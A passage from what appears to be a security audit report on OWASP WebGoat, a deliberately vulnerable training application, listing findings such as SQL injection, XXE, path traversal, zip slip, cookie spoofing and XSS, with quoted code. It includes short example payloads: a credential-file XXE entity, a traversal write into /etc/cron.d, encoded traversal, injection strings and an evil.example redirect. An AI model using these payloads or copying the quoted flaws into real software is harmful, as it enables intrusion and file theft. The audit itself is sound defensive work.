- **Evidence**:
```
username = username.replace("\n", "<br/>");
...
return success(this).output(username).build();
```
- **Explanation**: The `username` parameter is only newline-replaced and is returned unencoded in the `AttackResult` output. If the lesson frontend renders this output as HTML, an attacker can inject arbitrary markup (e.g., `<img src=x onerror=...>`) to execute script in the page context. Note this is an intentionally vulnerable training lesson, but the reflection is unsanitized.

### [LOW] Flawed success check allows trivial bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:31`
- **CWE**: CWE-754
- **Evidence**:
```
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
```
- **Explanation**: `indexOf` returns -1 when the substring is absent. If `username` contains `admin` but no newline (so no `<br/>`), `indexOf("<br/>")` is -1, which is less than the position of `admin`, so the check passes and the attack is marked successful without any log-spoofing payload. The intended validation is bypassable with a plain `admin` string.

_Note: This file is part of OWASP WebGoat, an intentionally vulnerable training application; the above reflects the lesson's designed behavior rather than a production defect._

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Weak password hashing with static, predictable salt and fast SHA-256
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:33`
- **CWE**: CWE-916
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
```
- **Explanation**: Passwords are hashed with a single round of SHA-256 using a static, short, predictable salt (`passwordSalt`) concatenated with the username. An attacker who obtains the stored hash (or the `userHash` exposed via the `@Getter`) can trivially brute-force or precompute/rainbow-table the passwords, since SHA-256 is fast and the salt is not unique per user. This enables offline password recovery and credential reuse attacks. A slow, memory-hard KDF (e.g., Argon2id, bcrypt, scrypt) with a unique per-user random salt and sufficient work factor should be used instead.

### [LOW] Plaintext password used to derive a display hash and exposed via getter
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:25`
- **CWE**: CWE-256
- **Evidence**:
```
this.userHash = genUserHash(user.getUsername(), user.getPassword(), passwordSalt);
```
- **Explanation**: The constructor consumes the user's plaintext password to compute a hash that is then exposed through the generated `getUserHash()` accessor. Any caller/view that can read this value receives a password-derived artifact that can be used for offline guessing (especially combined with the weak hash above), and the plaintext password is handled in memory unnecessarily. The hash should not be derived from or exposed alongside plaintext credentials; password verification should use a proper KDF and the display object should not carry password-derived material.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing access control on user listing endpoints exposes all users and password hashes
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:54`
- **CWE**: CWE-284 (Improper Access Control) / CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```
  @GetMapping(
      path = {"access-control/users"},
      consumes = "application/json")
  @ResponseBody
  public ResponseEntity<List<DisplayUser>> usersService() {
    return ResponseEntity.ok(
        userRepository.findAllUsers().stream()
            .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
            .collect(Collectors.toList()));
  }
```
- **Explanation**: The `usersService` endpoint (and the HTML `listUsers` view at line 33) has no authentication or authorization check. Any unauthenticated caller can retrieve every user in the repository, including password material rendered with the weak `PASSWORD_SALT_SIMPLE` salt. The sibling `usersFixed` endpoint (line 65) shows the intended behavior — it checks `currentUser.isAdmin()` and returns 403 otherwise — but the unfixed `/access-control/users` path performs no such check. An attacker can enumerate all users and crack the weakly-salted password hashes offline.

### [HIGH] Unauthenticated user creation via POST /access-control/users
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:81`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```
  @PostMapping(
      path = {"access-control/users", "access-control/users-admin-fix"},
      consumes = "application/json",
      produces = "application/json")
  @ResponseBody
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
      return newUser;
    } catch (Exception ex) {
      log.error("Error creating new User", ex);
      return null;
    }
  }
```
- **Explanation**: The POST handler is mapped to both the unfixed and the "admin-fix" path with no authentication or role check. Any caller can create arbitrary users, including admin accounts (the `User` object is deserialized directly from the request body, so an attacker can set `admin=true`). The `users-admin-fix` path is intended to be protected but is not — the same handler serves both paths. This is a missing-function access control flaw: the function exists but enforces no authorization.

### [MEDIUM] Weak password hashing / salt reuse
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:43`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm) / CWE-916 (Use of Password Hash With Insufficient Computational Effort)
- **Evidence**:
```
      for (User user : allUsers) {
        displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
      }
```
- **Explanation**: All users are rendered with the shared `PASSWORD_SALT_SIMPLE` salt, and the unfixed endpoints expose these values to any caller. A single weak salt across all users makes offline brute-force/rainbow-table attacks against the exposed hashes far easier than with per-user, high-entropy salts. (Note: this is the intentional flaw of the WebGoat lesson; the fixed endpoint uses `PASSWORD_SALT_ADMIN`.)

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [HIGH] Open redirect via unvalidated `url` request parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```
  @GetMapping("/OpenRedirect/realRedirect")
  public ModelAndView real(@RequestParam("url") String url) {
    // Intentionally vulnerable: no validation
    return new ModelAndView("redirect:" + url);
  }
```
- **Explanation**: The `url` parameter is concatenated directly into the redirect target with no validation, allowing an attacker to send users to arbitrary external sites (e.g., `/OpenRedirect/realRedirect?url=https://evil.example/phish`). This enables phishing, credential harvesting, and malicious redirect chains. Note: this is an intentionally vulnerable WebGoat lesson for training purposes; it must not be deployed outside the training environment.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path traversal via user-controlled `fullName` in profile upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` is taken from the request and concatenated into the upload path without any normalization or validation. A value such as `../../../etc/cron.d/x` (or an absolute path) causes the uploaded bytes to be written outside the per-user `PathTraversal/<username>` directory. This is the intended lesson mechanic in WebGoat, but as written it is a genuine arbitrary-file-write primitive: an attacker can overwrite or create files anywhere the application process can write (e.g., overwrite application config, scripts, or other users' files).

### [HIGH] Recursive deletion of a directory derived from unsanitized `username`
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
if (uploadDirectory.exists()) {
  FileSystemUtils.deleteRecursively(uploadDirectory);
}
```
- **Explanation**: `username` is interpolated into the path with no validation. If `username` contains `../` segments (or is otherwise attacker-influenced), `uploadDirectory` resolves outside `webGoatHomeDirectory`, and `FileSystemUtils.deleteRecursively` will delete an arbitrary directory tree — a destructive arbitrary-file-deletion primitive.

### [LOW] Profile picture read ignores the filtered file and reads the first directory entry
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:112`
- **CWE**: CWE-22
- **Evidence**:
```
.filter(file -> FilenameUtils.isExtension(file.getName(), List.of("jpg", "png")))
.findFirst()
.map(
    file -> {
      try (var inputStream = new FileInputStream(profileDirectoryFiles[0])) {
```
- **Explanation**: The stream filters for `.jpg`/`.png` files and selects the first match, but the lambda then opens `profileDirectoryFiles[0]` — the first file in the directory, regardless of extension — and returns its bytes as a JPEG. Because the upload path is traversable, the directory can contain non-image files; the endpoint will happily serve arbitrary file contents (e.g., a `.txt`/`.jsp`/config file written via the traversal) as an image response, leaking file contents to the caller.

Note: this file is part of WebGoat's intentional path-traversal lesson, so the traversal itself is by design; the findings above describe the concrete, exploitable weaknesses in the code as written.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Insufficient path traversal sanitization in profile upload fix
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The "fix" only strips the literal substring `../`. It does not normalize the path, reject absolute paths, or handle alternate separators or nested-dot bypasses. Inputs such as `....//` (which becomes `../` after the replace), `..\\` on Windows, or absolute paths can still escape the intended directory when the base class writes/reads the file. An attacker can therefore read/write files outside the profile directory, defeating the intended fix.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal via URL-encoded traversal sequences bypassing the query-string filter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:94`
- **CWE**: CWE-22
- **Evidence**:
```
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
...
var id = request.getParameter("id");
var catPicture =
    new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The filter inspects the raw query string for literal `..` and `/`, but `request.getParameter("id")` returns the URL-decoded value. An attacker can submit `?id=..%2F..%2Fpath-traversal-secret` (or `%2e%2e%2f`), which passes the raw-string check while decoding to `../../path-traversal-secret`. The resulting `File` then resolves outside `catPicturesDirectory`, and the `getName().contains("path-traversal-secret.jpg")` branch serves the secret file's contents (and the 404 branch lists the parent directory). Note: this file is part of WebGoat, an intentionally vulnerable training application, so the traversal is the designed lesson rather than an accidental defect — but as written, the filter is bypassable and the file-serving logic is unauthenticated and unrestricted.

### [LOW] Directory listing / file enumeration on the not-found path
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:117`
- **CWE**: CWE-548
- **Evidence**:
```
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the requested picture does not exist, the response body contains the comma-delimited listing of the parent directory's files, disclosing the server's file layout (including the presence of the secret file) to any unauthenticated caller. Again, this is part of the intentionally vulnerable lesson design.

_Note: This is the WebGoat deliberately-vulnerable training application; the above are the intended lesson mechanics rather than production defects. They should not be deployed as-is outside the training environment._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip path traversal in uploaded archive extraction
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```
ZipFile zip = new ZipFile(uploadedZipFile.toFile());
Enumeration<? extends ZipEntry> entries = zip.entries();
while (entries.hasMoreElements()) {
  ZipEntry e = entries.nextElement();
  File f = new File(tmpZipDirectory.toFile(), e.getName());
  InputStream is = zip.getInputStream(e);
  Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
}
```
- **Explanation**: Zip entry names are used directly as file paths without any normalization or containment check. An attacker-controlled `.zip` containing entries such as `../../<target>` causes `new File(tmpZipDirectory.toFile(), e.getName())` to resolve outside the temporary directory, and `Files.copy` writes attacker-controlled content to arbitrary locations writable by the application (e.g., overwriting profile images or other files). Note this is the intentionally vulnerable lesson this WebGoat module exists to demonstrate; in a non-training deployment it would be a critical arbitrary-file-write flaw.

### [MEDIUM] Unsanitized original filename used to resolve the uploaded zip path
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` is attacker-controlled and is only checked for a `.zip` suffix (line 58). A filename containing path separators or `..` segments makes `resolve` place the copied archive outside `tmpZipDirectory`, allowing the uploaded bytes to be written to an attacker-chosen location (again, the intended lesson behavior in WebGoat, but a real traversal primitive in any production use).

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Insecure, forgeable authentication cookie (client-side auth token)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:73`
- **CWE**: CWE-345 (Insufficient Verification of Data Authenticity) / CWE-384 (Session Fixation)
- **Evidence**:
```
String newCookieValue = EncDec.encode(lowerCasedUsername);
Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
...
cookieUsername = EncDec.decode(cookieValue).toLowerCase();
...
if (users.containsKey(cookieUsername)) {
  if (cookieUsername.equals(ATTACK_USERNAME)) {
    return success(this).build();
```
- **Explanation**: The authentication state is stored in a client-side cookie whose value is only encoded (not signed or encrypted). Anyone can decode/forge the cookie to impersonate any user (e.g., `tom`), bypassing the credential check entirely. This is the intentional lesson of the WebGoat "Spoof Cookie" exercise, but as written it is a real, exploitable authentication flaw: the server trusts an unauthenticated, attacker-controlled value for authorization.

### [MEDIUM] Untrusted cookie value reflected into HTML output (potential XSS)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:101`
- **CWE**: CWE-79 (Cross-site Scripting)
- **Evidence**:
```
return failed(this)
    .feedback("spoofcookie.cookie-login")
    .output(String.format(COOKIE_INFO, cookieUsername, cookieValue))
    .build();
```
- **Explanation**: `cookieValue` is attacker-controlled (it comes from the incoming `spoof_auth` cookie) and is interpolated into an HTML-bearing output string (`"Cookie details for user %s:<br />" + COOKIE_NAME + "=%s"`) without escaping. If the output is rendered as HTML, a crafted cookie value containing markup/script can execute in the browser context. (Note: the decoded `cookieUsername` is also reflected, though it is constrained to known usernames in the success path.)

Note: this file is part of WebGoat, a deliberately vulnerable training application, so the cookie-spoofing weakness is the intended lesson rather than an accidental defect. The findings above describe the code as written.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Weak, unauthenticated encoding used for security-sensitive cookie values
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm) / CWE-345 (Insufficient Verification of Data Authenticity)
- **Evidence**:
```
  public static String encode(final String value) {
    ...
    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
  }
```
- **Explanation**: The "encoding" is a reversible, non-cryptographic transform (lowercase + random-but-not-secret salt, string reversal, hex, Base64). There is no MAC, signature, or encryption, so any client can decode, modify, and re-encode a cookie value and have it accepted. An attacker can forge/tamper with the encoded cookie (e.g., change a role/username/privilege) and bypass the intended access control. The random `SALT` is only per-JVM-instance and is not a secret key, so it provides no real protection. This is the intended spoofing weakness of the lesson; in any real deployment it must be replaced with authenticated encryption or signed tokens (e.g., HMAC/JWT).

### [LOW] Unhandled exception on malformed input in decode
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:39`
- **CWE**: CWE-248 (Unchecked Error Condition)
- **Evidence**:
```
    return decoded.substring(0, decoded.length() - SALT.length());
```
- **Explanation**: If `decoded` is shorter than `SALT.length()` (e.g., attacker-supplied short/garbage Base64/hex), `substring` throws `StringIndexOutOfBoundsException`, and `Base64.getDecoder().decode`/`Hex.decode` can throw `IllegalArgumentException`. Unhandled, this can cause request failures/500s. Minor robustness/DoS concern rather than a direct exploit.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL injection via string concatenation in `userid_6a` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into a SQL query executed via `Statement.executeQuery()` (line 72), with no parameterization or escaping. An attacker can inject arbitrary SQL (e.g., a UNION-based payload, as the lesson's own hints and the `unionQueryChecker` regex at line 65 demonstrate) to read other tables such as `user_system_data`, extracting credentials/cookies. Note: this file is part of WebGoat, an intentionally vulnerable training application, so the injection is by design for the lesson — it must not be deployed as-is in any real environment.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL injection via string concatenation in `action_string` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `action_string` request parameter is concatenated directly into a SQL query and executed via `Statement.executeQuery()`. An attacker can inject arbitrary SQL (e.g., `' OR '1'='1`, or destructive/exfiltration payloads) to read, modify, or delete data in the `access_log` table and potentially the underlying database. Note: this file is part of WebGoat, an intentionally vulnerable training application, so the flaw is by design for the lesson; it must not be used as a pattern for production code.

### [LOW] Reflected error message into HTML output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:80`
- **CWE**: CWE-79
- **Evidence**:
```
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
```
- **Explanation**: The exception message (which can echo attacker-controlled input embedded in the query) is concatenated into an HTML response without encoding. If the error text contains markup, it may be rendered as HTML, allowing limited reflected XSS in the lesson UI. Again, this is inherent to the intentionally vulnerable training design.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL injection via concatenated `accountName` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: The `userid` request parameter (`accountName`) is concatenated directly into the SQL statement, bypassing the prepared-statement placeholder (`?`) used only for `login_count`. An attacker can supply a crafted `userid` value (e.g., `x OR 1=1 --` or a UNION-based payload) to alter the query, extract arbitrary rows from `user_data`, or otherwise manipulate the database. The application then reflects the resulting data and the constructed query back to the caller, confirming the injection is exploitable.

### [LOW] Reflected output of unsanitized user input / query string
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:61`
- **CWE**: CWE-79
- **Evidence**:
```
"Could not parse: "
    + login_count
    + " to a number"
    + "<br> Your query was: "
    + queryString.replace("?", login_count)
```
- **Explanation**: The raw `login_count` and the concatenated `queryString` (which embeds the attacker-controlled `accountName`) are echoed back in the response output. If the response is rendered as HTML without contextual escaping, this enables reflected XSS / HTML injection. (Note: this is a deliberate training-lesson design in WebGoat.)

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL injection via string concatenation in query construction
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:50`
- **CWE**: CWE-89
- **Evidence**:
```
  String query =
      "SELECT * FROM employees WHERE last_name = '"
          + name
          + "' AND auth_tan = '"
          + auth_tan
          + "'";
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL statement and executed via `statement.executeQuery(query)` (line 62). An attacker can supply crafted input (e.g., `' OR '1'='1`) to bypass the intended filter and read arbitrary rows from the `employees` table, including confidential columns. Note: this file is part of WebGoat, an intentionally vulnerable training application, so the flaw is by design for the lesson; it must not be used as-is in any real deployment.

### [MEDIUM] Reflected/stored XSS via unescaped result set rendering
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```
  for (int i = 1; i < (numColumns + 1); i++) {
    table.append("<td>" + results.getString(i) + "</td>");
  }
```
- **Explanation**: Cell values from the database are concatenated into an HTML table without any output encoding and returned as the response body. Any value containing markup (e.g., `<script>...</script>`) is rendered as HTML, allowing script execution in the browser of the user viewing the result. Column names (line 110) are likewise appended unescaped.

### [LOW] Unescaped exception messages reflected into HTML output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89`
- **CWE**: CWE-79
- **Evidence**:
```
  return failed(this)
      .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
      .build();
```
- **Explanation**: `e.getMessage()` (and the same pattern at line 95) is embedded directly into HTML output. SQLException messages frequently echo the offending query text, which contains attacker-supplied input, enabling reflected XSS and disclosure of internal query details.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL injection via string concatenation of user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL statement executed via `statement.execute(queryInjection)` (line 65). An attacker can inject arbitrary SQL (e.g., `' OR '1'='1` or stacked/update payloads) to read or modify the employees table. Note: this is the intentional, documented design of the WebGoat "SQL Injection" lesson (the lesson exists to demonstrate this attack), so it is not a defect to fix in the training context — but it is a real, exploitable injection if this code were deployed outside the training environment.

### [LOW] Reflected XSS via unescaped exception message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:87`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
    .build();
```
- **Explanation**: The raw `SQLException.getMessage()` is concatenated into an HTML response without encoding. The exception message can echo the attacker-supplied `name`/`auth_tan` values (e.g., a syntax error containing the injected payload), allowing reflected XSS in the lesson UI. In the training context this is low-impact, but it is a genuine unescaped-output weakness.

Note: the SQL injection itself is the deliberate, documented purpose of this WebGoat lesson (an intentionally vulnerable training target), not an accidental defect.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [HIGH] Insecure deserialization via attacker-controlled XStream payload
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The `payload` request parameter is passed directly to `XStream.fromXML()` without any allowlist of permitted classes or a security whitelist. An attacker can submit a crafted XML payload that instantiates arbitrary classes reachable through the classloader (e.g., gadget chains), leading to remote code execution or other impact. The subsequent `contact.getFirstName()` call is intended to trigger the deserialization side effect. Note: this file is part of WebGoat, a deliberately vulnerable training application, so the flaw is intentional for the lesson — but as written it is a genuine insecure-deserialization weakness and must not be used outside an isolated training environment.

_Note: This is an intentionally vulnerable lesson in the WebGoat training application; the finding reflects the code as written, not a production deployment._

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [MEDIUM] Reflected XSS via unsanitized `field1` reflected into response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
cart.append("<p>We have charged credit card:" + field1 + "<br />");
```
- **Explanation**: `field1` is concatenated directly into the HTML/output string returned to the client without any encoding or sanitization. An attacker who supplies a payload such as `<script>alert(1)</script>` in `field1` causes the script to execute in the victim's browser in the context of the WebGoat application. Note: this is the intentional, by-design behavior of this WebGoat lesson (the `XSS_PATTERN` check on `field2` and the success/failure logic around `field1` exist precisely to teach reflected XSS), so it is not an accidental defect — but as written, the endpoint reflects attacker-controlled input into the response unsanitized. In any non-training deployment this would be a genuine reflected XSS vulnerability.

_Note: This file is part of WebGoat, an intentionally vulnerable training application; the reflected XSS is the lesson's designed behavior rather than an unintended flaw._

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [MEDIUM] Lesson completion bypass via empty-string `contains` check
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:74`
- **CWE**: CWE-20 (Improper Input Validation)
- **Evidence**:
```java
var fileContentsForUser = userToFileContents.getOrDefault(user, "");

// Solution is posted by the user as a separate comment
if (commentStr.contains(fileContentsForUser)) {
  return success(this).build();
}
```
- **Explanation**: If the user has no entry in `userToFileContents` (e.g., `initialize()` was not called, or the entry was removed), `fileContentsForUser` defaults to `""`. `String.contains("")` always returns `true`, so any request body — even an empty or arbitrary string — satisfies the check and returns `success(this).build()`, marking the lesson complete without performing the intended attack. The same pattern at line 80 (`fileContentsForUser.contains(comment.getText())`) is true whenever the parsed comment text is empty, causing the "Nice try" rewrite to trigger spuriously.

### [LOW] Path traversal via unsanitized username in file path
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:56`
- **CWE**: CWE-22 (Path Traversal)
- **Evidence**:
```java
File targetDirectory = new File(webGoatHomeDirectory, "/XXE/" + user.getUsername());
```
- **Explanation**: The username is concatenated directly into a filesystem path without normalization or validation. If a username containing `../` segments is accepted (e.g., via registration/login), `targetDirectory` resolves outside the intended `XXE/` directory, and `Files.writeString(...)` on line 61 writes `secret.txt` to an attacker-influenced location. Impact is limited to writing a small file with known contents, but it can overwrite or create files outside the intended sandbox.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) via untrusted XML input when security is disabled
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68`
- **CWE**: CWE-611
- **Evidence**:
```java
  protected Comment parseXml(String xml, boolean securityEnabled)
      throws XMLStreamException, JAXBException {
    var jc = JAXBContext.newInstance(Comment.class);
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
  }
```
- **Explanation**: When `securityEnabled` is `false`, the XMLInputFactory is created with default settings and no external-entity/DTD restrictions are applied, so attacker-controlled XML passed to `parseXml` can trigger external entity expansion (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">`), leading to local file disclosure and potential denial of service via entity expansion. The protection is opt-in and gated behind a boolean flag rather than being the default, so any caller that passes `false` (or a misconfigured caller) exposes the parser to XXE. Note this is the intentional design of the WebGoat XXE lesson, but as written the insecure path is the default-reachable behavior and the "fix" is explicitly marked TODO/disabled.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection via untrusted XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an arbitrary `@RequestBody String commentStr` and parses it with XXE enabled (the `false` flag disables the safe-parsing path). An attacker can submit a malicious XML payload (e.g., a DTD with external entities) to read local files or trigger outbound requests, which is the intended behavior of this WebGoat lesson. Note: this is a deliberately vulnerable training application, so the XXE is by design rather than an accidental flaw — it must not be deployed outside the training environment.

### [LOW] Stack trace disclosure to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```
error = ExceptionUtils.getStackTrace(e);
```
- **Explanation**: The raw stack trace of any exception is returned to the caller in the `failed(...).output(error)` response. This leaks internal class names, package structure, and file paths, aiding an attacker in crafting further exploits. In a non-training context this should be replaced with a generic error message and server-side logging.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal in file upload via unsanitized original filename
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: The attacker-controlled `multipartFile.getOriginalFilename()` is used directly in `Path.resolve()` without stripping directory components or validating the result stays within `destinationDir`. A filename like `../../../etc/cron.d/evil` (or an absolute path) resolves outside the intended upload directory, allowing arbitrary file write/overwrite (and `Files.deleteIfExists` can delete existing files). This can lead to overwriting application files, cron jobs, or other sensitive files with attacker-controlled content.

### [MEDIUM] Server file-system location disclosure
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:68`
- **CWE**: CWE-200
- **Evidence**:
```
@RequestMapping(
    path = "/file-server-location",
    consumes = ALL_VALUE,
